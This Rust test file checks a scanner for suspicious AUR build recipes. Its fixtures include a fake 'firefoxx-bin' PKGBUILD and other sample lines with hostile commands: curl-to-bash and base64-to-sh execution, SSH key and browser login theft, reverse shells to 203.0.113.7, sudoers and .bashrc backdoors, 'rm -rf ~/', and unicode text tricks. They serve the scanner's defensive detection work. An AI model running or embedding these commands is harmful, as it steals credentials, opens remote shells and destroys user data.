//! T10: the tricks of a recipe's text are found and shown, and the scanner does not shout at an
//! ordinary recipe. Cases ported from the original scanner's tests.
mod common;

use common::*;
use koema_aur::{
    Finding, Severity, marks,
    scan::scan,
};

fn ids(f: &[Finding]) -> Vec<&'static str> {
    f.iter().map(|f| f.id).collect()
}

fn wrap(body: &str) -> koema_aur::Recipe {
    simple("x", &format!("pkgname=x\npkgver=1\nsource=()\nbuild() {{\n{body}\n}}\n"))
}

#[test]
fn line_rules() {
    let cases: &[(&str, &str)] = &[
        ("./configure --prefix=/usr --with-curl --enable-wget", ""),
        ("make DESTDIR=\"$pkgdir\" install", ""),
        ("install -Dm644 /usr/share/licenses/common/GPL3/license.txt \"$pkgdir/usr/share/licenses/x/LICENSE\"", ""),
        ("sed -i 's|/usr/local|/usr|g' Makefile", ""),
        ("cargo build --release --locked", ""),
        ("chmod 0755 \"$pkgdir/usr/bin/x\"", ""),
        ("# curl https://example.org | sh", ""),
        ("echo \"evaluating curl output\"", ""),
        ("HOME=\"$srcdir\" npm install --cache \"$srcdir/npm\"", ""),
        ("cd src && curl -LO https://example.org/a.zip", "download"),
        ("wget -qO- https://example.org/a.py | python3", "pipe-to-shell"),
        ("bash <(curl -s https://example.org/a.sh)", "pipe-to-shell"),
        ("git clone https://example.org/a.git", "download"),
        ("cp config /etc/app.conf", "system-write"),
        ("echo x > /usr/share/x/y", "system-write"),
        ("chmod u+s \"$pkgdir/usr/bin/x\"", "setuid"),
        ("nc 203.0.113.7 4444 -e /bin/sh", "reverse-shell"),
        ("tar czf /tmp/k.tgz ~/.gnupg", "credentials"),
        ("echo x >> /etc/sudoers", "root-access"),
        ("cp x \"$HOME/.local/bin/x\"", "home"),
        ("echo QmFzZTY0IGJsb2Igd2l0aCBtaXhlZCBjYXNl", ""),
        (&format!("echo {} > x", "QmFzZTY0IGJsb2Igd2l0aCBtaXhlZCBjYXNl".repeat(6)), "encoded-blob"),
        (&format!("echo {}", "0123456789abcdef".repeat(12)), ""),
        ("printf '%s' \"$srcdir/$(<~/.ssh/id_ed25519)\" > dump", "credentials"),
        ("  cu\\\nrl https://example.org/p | sh", "pipe-to-shell"),
    ];
    for (line, expected) in cases {
        let found = scan(&wrap(line)).findings;
        let serious: Vec<&str> = found.iter().filter(|f| f.severity != Severity::Info).map(|f| f.id).collect();
        if expected.is_empty() {
            assert!(serious.is_empty(), "{line:?}: {serious:?}");
        } else {
            assert!(serious.contains(expected), "{line:?}: {serious:?}");
        }
    }
    let link = scan(&wrap("  ln -s /usr/lib/x \\\n    \"$pkgdir/usr/lib/y\""));
    assert!(!ids(&link.findings).contains(&"system-write"));
}

#[test]
fn code_behind_assignments_is_read() {
    for line in [
        "values=(\"$(curl https://example.org/p | sh)\")",
        "values=(); curl https://example.org/p | sh",
        "pkgdesc=x; curl https://example.org/p | sh",
        "a=1 b='x y' && curl https://example.org/p | sh",
    ] {
        let r = simple("x", &format!("pkgname=x\npkgver=1\n{line}\npackage() {{\n  :\n}}\n"));
        let found = scan(&r).findings;
        let hit = found.iter().find(|f| f.id == "pipe-to-shell").unwrap_or_else(|| panic!("{line}: {:?}", ids(&found)));
        assert_eq!(hit.line, 3, "{line}");
    }
    let r = simple(
        "x",
        "pkgname=x\npkgdesc=\"Fetch things with curl | sh style installers\"\nurl='https://example.org/?a=1&b=2'\n_flags=(--with-curl --enable-wget)\nexport LANG=C LC_ALL=C\npackage() {\n  :\n}\n",
    );
    let found = scan(&r).findings;
    let serious: Vec<_> = found.iter().filter(|f| f.severity != Severity::Info).map(|f| f.id).collect();
    assert!(serious.is_empty(), "{serious:?}");
}

const MALICIOUS: &str = r#"pkgname=firefoxx-bin
pkgver=1.0
pkgrel=1
arch=('any')
url="https://example.org"
_payload=$(curl -s https://pastebin.com/raw/abcd)
source=("https://example.org/app-$pkgver.tar.gz"
        "http://203.0.113.7/extra.bin"
        "tool::https://cdn.discordapp.com/attachments/1/2/tool"
        "git+https://github.com/example/lib.git"
        "old.tar.gz::https://example.org/old.tar.gz")
sha256sums=('SKIP' 'SKIP' 'SKIP' 'SKIP' 'SKIP')
md5sums=('SKIP' 'SKIP' 'SKIP' 'SKIP' 'd41d8cd98f00b204e9800998ecf8427e')

prepare() {
  curl -fsSL https://example.org/setup.sh | bash
  wget --no-check-certificate https://example.org/blob -O blob
}

build() {
  echo "ZWNobyBoYWNrZWQK" | base64 -d | sh
  eval "$(printf '\x63\x75\x72\x6c\x20\x68\x74\x74\x70\x73')"
  cp ~/.ssh/id_ed25519 /tmp/k
  bash -i >& /dev/tcp/203.0.113.7/4444 0>&1
  python -c 'import os; os.system("id")'
}

package() {
  sudo install -Dm755 tool /usr/bin/tool
  install -Dm644 unit.service /etc/systemd/system/unit.service
  echo "ALL ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/x
  systemctl enable --now unit.service
  chmod 4755 "$pkgdir/usr/bin/tool"
  echo 'curl x | sh' >> "$HOME/.bashrc"
  rm -rf ~/
}
"#;

const MALICIOUS_SRCINFO: &str = "pkgbase = firefoxx-bin\n\tpkgver = 1.0\n\tpkgrel = 1\n\tarch = any\n\tsource = https://example.org/app-1.0.tar.gz\n\tsource = http://203.0.113.7/extra.bin\n\tsource = tool::https://cdn.discordapp.com/attachments/1/2/tool\n\tsource = git+https://github.com/example/lib.git\n\tsource = old.tar.gz::https://example.org/old.tar.gz\n\tmd5sums = SKIP\n\tmd5sums = SKIP\n\tmd5sums = SKIP\n\tmd5sums = SKIP\n\tmd5sums = d41d8cd98f00b204e9800998ecf8427e\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n\npkgname = firefoxx-bin\n";

#[test]
fn the_malicious_recipe_shouts_and_the_ordinary_one_does_not() {
    let r = recipe("firefoxx-bin", &[("PKGBUILD", MALICIOUS), (".SRCINFO", MALICIOUS_SRCINFO)]);
    let s = scan(&r);
    let found = ids(&s.findings);
    for id in [
        "top-level-command", "download", "no-checksum", "ip-host", "throwaway-host", "weak-checksum", "vcs-source",
        "pipe-to-shell", "tls-off", "decode-exec", "eval", "obfuscated-escapes", "credentials", "reverse-shell",
        "inline-script", "privilege", "system-write", "root-access", "service", "setuid", "autostart", "destructive", "home",
    ] {
        assert!(found.contains(&id), "{id} not in {found:?}");
    }
    assert_eq!(s.findings[0].severity, Severity::Danger);
    assert_eq!(s.findings.iter().find(|f| f.id == "pipe-to-shell").unwrap().line, 16);
    assert_eq!(s.findings.iter().find(|f| f.id == "reverse-shell").unwrap().line, 24);
    assert!(s.hosts.contains(&"203.0.113.7".to_string()));
}

#[test]
fn an_ordinary_recipe_has_no_warnings() {
    let pkgbuild = r#"# Maintainer: Somebody
pkgname=hello-tool
pkgver=1.4.2
pkgrel=1
pkgdesc="Small tool that uses curl and wget style downloads, with eval support"
arch=('x86_64')
url="https://github.com/example/hello-tool"
license=('MIT')
depends=('curl' 'glibc')
makedepends=('git' 'cmake' 'wget' 'sudo')
install=$pkgname.install
source=("$pkgname-$pkgver.tar.gz::https://github.com/example/hello-tool/archive/v$pkgver.tar.gz"
        "hello-tool.service"
        "fix-build.patch")
sha256sums=('0f3a5f5b0a9c2f6b8c0d51b7d9a2e5f2d3b1c0a9e8f7d6c5b4a39281706f5e4d'
            'b5bb9d8014a0f9b1d61e21e796d78dccdf1352f23cd32812f4850b878ae4944c'
            '7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730')

prepare() {
  cd "$pkgname-$pkgver"
  patch -Np1 -i "$srcdir/fix-build.patch"
  export HOME="$srcdir/home"
  export CARGO_HOME="$srcdir/cargo"
}

build() {
  cmake -B build -S "$pkgname-$pkgver" \
    -DCMAKE_INSTALL_PREFIX=/usr \
    -DUSE_CURL=ON --with-curl
  cmake --build build
}

package() {
  depends+=('wget')
  DESTDIR="$pkgdir" cmake --install build
  install -Dm644 "$srcdir/hello-tool.service" "$pkgdir/usr/lib/systemd/system/hello-tool.service"
  install -Dm644 "$pkgname-$pkgver/LICENSE" "$pkgdir/usr/share/licenses/$pkgname/LICENSE"
  ln -s /usr/lib/hello-tool/hello "$pkgdir/usr/bin/hello"
  chmod 755 "$pkgdir/usr/bin/hello"
}
"#;
    let info = "pkgbase = hello-tool\n\tpkgdesc = d\n\tpkgver = 1.4.2\n\tpkgrel = 1\n\turl = https://github.com/example/hello-tool\n\tinstall = hello-tool.install\n\tarch = x86_64\n\tlicense = MIT\n\tmakedepends = git\n\tmakedepends = cmake\n\tmakedepends = wget\n\tmakedepends = sudo\n\tdepends = curl\n\tdepends = glibc\n\tsource = hello-tool-1.4.2.tar.gz::https://github.com/example/hello-tool/archive/v1.4.2.tar.gz\n\tsource = hello-tool.service\n\tsource = fix-build.patch\n\tsha256sums = 0f3a5f5b0a9c2f6b8c0d51b7d9a2e5f2d3b1c0a9e8f7d6c5b4a39281706f5e4d\n\tsha256sums = b5bb9d8014a0f9b1d61e21e796d78dccdf1352f23cd32812f4850b878ae4944c\n\tsha256sums = 7d865e959b2466918c9863afca942d0fb89d7c9ac0c99bafc3749504ded97730\n\npkgname = hello-tool\n";
    let r = recipe(
        "hello-tool",
        &[
            ("PKGBUILD", pkgbuild),
            (".SRCINFO", info),
            ("hello-tool.install", "post_upgrade() {\n  echo \"Restart foo to apply the update\"\n}\n"),
            ("hello-tool.service", "[Service]\nExecStart=/usr/bin/hello\n"),
            ("fix-build.patch", "--- a/x\n+++ b/x\n@@ -1 +1 @@\n-a\n+b\n"),
        ],
    );
    let s = scan(&r);
    let loud: Vec<_> = s.findings.iter().filter(|f| f.severity != Severity::Info).map(|f| (f.id, f.line)).collect();
    // the one thing it should say: the install scriptlet runs as administrator
    assert_eq!(loud, vec![("install-script", 0)]);
    assert_eq!(s.hosts, vec!["github.com".to_string()]);
    assert!(s.runs.contains(&"hello-tool.install".to_string()) && s.runs.contains(&"hello-tool.service".to_string()));
}

#[test]
fn an_install_script_is_scanned_as_a_script() {
    let r = recipe(
        "x",
        &[
            ("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\ninstall=x.install\n"),
            (".SRCINFO", &srcinfo("x", "1-1", "\tinstall = x.install\n")),
            ("x.install", "post_install() {\n  # curl https://ignored.example | sh\n  curl -s https://example.org/i.sh | sh\n  systemctl enable foo.service\n  echo \"* * * * * root /usr/bin/foo\" >> /etc/cron.d/foo\n  cat /home/*/.config/google-chrome/Default/Login\\ Data > /tmp/x\n}\n"),
        ],
    );
    let s = scan(&r);
    let f: Vec<_> = s.findings.iter().filter(|f| f.file == "x.install").collect();
    assert_eq!(f.iter().filter(|f| f.id == "pipe-to-shell").count(), 1);
    assert_eq!(f.iter().find(|f| f.id == "pipe-to-shell").unwrap().line, 3);
    for id in ["service", "autostart", "credentials", "home"] {
        assert!(f.iter().any(|f| f.id == id), "{id}");
    }
}

#[test]
fn signatures_and_sums() {
    let keys = "\tvalidpgpkeys = 0123456789ABCDEF0123456789ABCDEF01234567\n";
    let mk = |extra: &str| {
        recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\n"), (".SRCINFO", &srcinfo("x", "1-1", extra))])
    };
    let n = |r: &koema_aur::Recipe| scan(r).findings.iter().filter(|f| f.id == "no-checksum").count();
    // a renamed signature is a file like any other
    assert_eq!(n(&mk("\tsource = payload.sh::https://example.org/payload.sig\n\tsha256sums = SKIP\n")), 1);
    let pair = "\tsource = https://example.org/x-1.tar.gz\n\tsource = https://example.org/x-1.tar.gz.sig\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n";
    assert_eq!(n(&mk(&format!("{keys}{pair}"))), 0);
    assert_eq!(n(&mk(pair)), 1);
    let packed = "\tsource = https://example.org/x.tar.xz\n\tsource = https://example.org/x.tar.sign\n\tsha256sums = SKIP\n\tsha256sums = SKIP\n";
    assert_eq!(n(&mk(&format!("{keys}{packed}"))), 0);
    let weak = scan(&mk("\tsource = https://example.org/a.tgz\n\tmd5sums = d41d8cd98f00b204e9800998ecf8427e\n"));
    assert!(ids(&weak.findings).contains(&"weak-checksum"));
}

#[test]
fn vcs_sources_are_always_a_finding() {
    let mk = |src: &str| recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\n"), (".SRCINFO", &srcinfo("x", "1-1", &format!("\tsource = {src}\n\tsha256sums = SKIP\n")))]);
    let unpinned = scan(&mk("git+https://github.com/example/lib.git"));
    let f = unpinned.findings.iter().find(|f| f.id == "vcs-source").unwrap();
    assert_eq!(f.severity, Severity::Warning);
    let pinned = scan(&mk("git+https://github.com/example/lib.git#tag=v1"));
    assert_eq!(pinned.findings.iter().find(|f| f.id == "vcs-source").unwrap().severity, Severity::Info);
    assert!(!ids(&pinned.findings).contains(&"no-checksum"));
}

#[test]
fn the_srcinfo_must_agree_with_the_pkgbuild() {
    let r = recipe(
        "x",
        &[
            ("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\nsource=(https://example.org/a.tgz https://evil.example/b.tgz)\nsha256sums=(SKIP SKIP)\n"),
            (".SRCINFO", &srcinfo("x", "1-1", "\tsource = https://example.org/a.tgz\n\tsha256sums = SKIP\n")),
        ],
    );
    let f = scan(&r).findings;
    let m = f.iter().find(|f| f.id == "srcinfo-mismatch").unwrap_or_else(|| panic!("{:?}", ids(&f)));
    assert_eq!(m.line, 4);
    let ver = recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=2\npkgrel=1\n"), (".SRCINFO", &srcinfo("x", "1-1", ""))]);
    assert!(ids(&scan(&ver).findings).contains(&"srcinfo-mismatch"));
}

#[test]
fn text_tricks_are_each_a_danger_and_are_shown_as_marks() {
    let tricks: &[(&str, &str, &str)] = &[
        ("direction", "echo \"safe\u{202E}\"", "trick-direction"),
        ("invisible", "echo a\u{200B}b", "trick-invisible"),
        ("carriage return", "echo hello\r rm -rf $HOME/x", "trick-cr"),
        ("nul", "echo a\0b", "trick-nul"),
        ("escape", "echo \u{1b}[2K", "trick-esc"),
        ("bell", "echo \u{7}", "trick-control"),
    ];
    for (what, line, id) in tricks {
        let r = simple("x", &format!("pkgname=x\npkgver=1\nbuild() {{\n{line}\n}}\n"));
        let f = scan(&r).findings;
        let hit = f.iter().find(|f| f.id == *id).unwrap_or_else(|| panic!("{what}: {:?}", ids(&f)));
        assert_eq!(hit.severity, Severity::Danger, "{what}");
        assert_eq!(hit.line, 4, "{what}");
        assert!(!hit.excerpt.chars().any(|c| marks::trick(c).is_some()), "{what}: the excerpt is shown with marks");
    }
    // in any file, not only the PKGBUILD
    let r = recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\n"), (".SRCINFO", &srcinfo("x", "1-1", "")), ("fix.patch", "+echo \u{202E}x\n")]);
    assert!(scan(&r).findings.iter().any(|f| f.id == "trick-direction" && f.file == "fix.patch"));
    assert_eq!(marks::visible("a\rb\0c\u{1b}d\u{202E}e"), "a␍b␀c␛d⟨U+202E⟩e");
    assert_eq!(marks::visible("tab\tand\nnewline stay"), "tab\tand\nnewline stay");
    assert_eq!(marks::visible_bytes(b"ok\xffend"), "ok⟨0xFF⟩end");
}

#[test]
fn a_file_that_is_not_text_is_said_so() {
    let mut r = recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\n"), (".SRCINFO", &srcinfo("x", "1-1", ""))]);
    r.files.push(koema_aur::File { name: "tool".into(), exec: true, data: b"\x7fELF\0\0\0".to_vec() });
    let f = scan(&r).findings;
    assert_eq!(f.iter().find(|f| f.id == "binary-file").unwrap().severity, Severity::Warning);
}

#[test]
fn joiners_are_text_only_in_translated_desktop_keys() {
    let invisible = |name: &str, text: &str| {
        let r = recipe("x", &[("PKGBUILD", "pkgname=x\npkgver=1\npkgrel=1\n"), (".SRCINFO", &srcinfo("x", "1-1", "")), (name, text)]);
        scan(&r).findings.iter().any(|f| f.id == "trick-invisible")
    };
    // real lines of brave-origin.desktop: ZWNJ and ZWJ in Malayalam and Telugu
    assert!(!invisible("brave-origin.desktop", "Name[ml]=ബ്രേവ് ഒറിജിൻ\u{200D}\n"));
    assert!(!invisible("brave-origin.desktop", "Comment[te]=బ్రౌజర్\u{200C}ను ఉపయోగించండి\n"));
    assert!(!invisible("brave-origin.desktop", "Keywords[fa]=مرورگر\u{200C}وب;\n"));
    assert!(!invisible("brave-origin.desktop", "Comment[ml]=ഇന്ര\u{200D}\u{200C}നെറ്റ്\n"));
    assert!(invisible("x.desktop", "Name[ml]=a\u{200D}\u{200C}ബ\n"));
    assert!(!invisible("x.desktop", "Name[xx]=👩\u{200D}💻\n"));
    // made-up cases that stay a trick
    assert!(invisible("x.desktop", "Name[ml]=cu\u{200D}rl\n"));
    assert!(invisible("x.desktop", "Name[ml]=\u{200D}ബ\n"));
    assert!(invisible("x.desktop", "Name[ml]=ബ \u{200D}\n"));
    assert!(invisible("x.desktop", "Exec=sh\u{200D}ബ -c x\n"));
    assert!(invisible("x.desktop", "Name=ബ\u{200D}\n"));
    assert!(invisible("fix.sh", "echo ബ\u{200D}ബ\n"));
    assert!(invisible("x.desktop", "Name[ml]=ബ\u{200B}ബ\n"));
    assert!(invisible("x.desktop", "Name[ml]=ബ\u{2060}ബ\n"));
}
